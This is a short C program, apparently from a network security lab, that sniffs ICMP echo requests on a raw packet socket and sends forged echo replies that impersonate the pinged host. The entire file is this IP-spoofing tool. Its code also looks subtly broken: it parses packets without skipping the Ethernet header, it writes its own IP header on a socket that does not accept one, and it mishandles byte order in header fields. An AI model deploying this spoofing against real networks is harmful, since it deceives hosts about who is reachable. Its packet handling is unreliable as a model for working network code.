#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <arpa/inet.h>
#include <netinet/ether.h>

// Function to calculate the checksum
unsigned short checksum(void *b, int len) {    
    unsigned short *buf = b;
    unsigned int sum = 0;
    unsigned short result;

    for (sum = 0; len > 1; len -= 2)
        sum += *buf++;
    if (len == 1)
        sum += *(unsigned char*)buf;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    result = ~sum;
    return result;
}

// Function to send a spoofed ICMP echo reply
void send_spoofed_reply(struct iphdr *ip, struct icmphdr *icmp) {
    int sockfd;
    struct sockaddr_in dest;

    // Set up the destination address
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = ip->saddr;

    // Create raw socket
    if ((sockfd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP)) < 0) {
        perror("socket creation failed");
        exit(EXIT_FAILURE);
    }

    // Set up the spoofed IP header
    struct iphdr spoofed_ip;
    memset(&spoofed_ip, 0, sizeof(spoofed_ip));
    spoofed_ip.ihl = 5;
    spoofed_ip.version = 4;
    spoofed_ip.tos = 0;
    spoofed_ip.tot_len = sizeof(struct iphdr) + sizeof(struct icmphdr);
    spoofed_ip.id = htonl(54321); // Random ID
    spoofed_ip.frag_off = 0;
    spoofed_ip.ttl = 255;
    spoofed_ip.protocol = IPPROTO_ICMP;
    spoofed_ip.saddr = ip->daddr;
    spoofed_ip.daddr = ip->saddr;

    // Set up the spoofed ICMP header
    struct icmphdr spoofed_icmp;
    memset(&spoofed_icmp, 0, sizeof(spoofed_icmp));
    spoofed_icmp.type = ICMP_ECHOREPLY;
    spoofed_icmp.un.echo.id = icmp->un.echo.id;
    spoofed_icmp.un.echo.sequence = icmp->un.echo.sequence;
    spoofed_icmp.checksum = 0;
    spoofed_icmp.checksum = checksum(&spoofed_icmp, sizeof(spoofed_icmp));

    // Combine IP and ICMP headers
    char packet[4096];
    memset(packet, 0, sizeof(packet));
    memcpy(packet, &spoofed_ip, sizeof(spoofed_ip));
    memcpy(packet + sizeof(spoofed_ip), &spoofed_icmp, sizeof(spoofed_icmp));

    // Send the packet
    if (sendto(sockfd, packet, spoofed_ip.tot_len, 0, (struct sockaddr *)&dest, sizeof(dest)) < 0) {
        perror("sendto failed");
    } else {
        printf("Spoofed reply sent to %s\n", inet_ntoa(dest.sin_addr));
    }

    close(sockfd);
}

// Function to sniff ICMP echo requests
void sniff_icmp(void) {
    int sockfd;
    char buffer[4096];
    struct sockaddr_in src_addr;
    socklen_t addr_len;

    // Create raw socket
    if ((sockfd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL))) < 0) {
        perror("socket creation failed");
        exit(EXIT_FAILURE);
    }

    while (1) {
        addr_len = sizeof(src_addr);
        int n = recvfrom(sockfd, buffer, sizeof(buffer), 0, (struct sockaddr *)&src_addr, &addr_len);
        if (n < 0) {
            perror("recvfrom failed");
            close(sockfd);
            exit(EXIT_FAILURE);
        }

        struct iphdr *ip = (struct iphdr *)buffer;
        struct icmphdr *icmp = (struct icmphdr *)(buffer + sizeof(struct iphdr));
        
        // Check if it's an ICMP echo request
        if (ip->protocol == IPPROTO_ICMP && icmp->type == ICMP_ECHO) {
            printf("ICMP echo request from %s\n", inet_ntoa(*(struct in_addr *)&ip->saddr));
            send_spoofed_reply(ip, icmp);
        }
    }

    close(sockfd);
}

int main() {
    sniff_icmp();
    return 0;
}
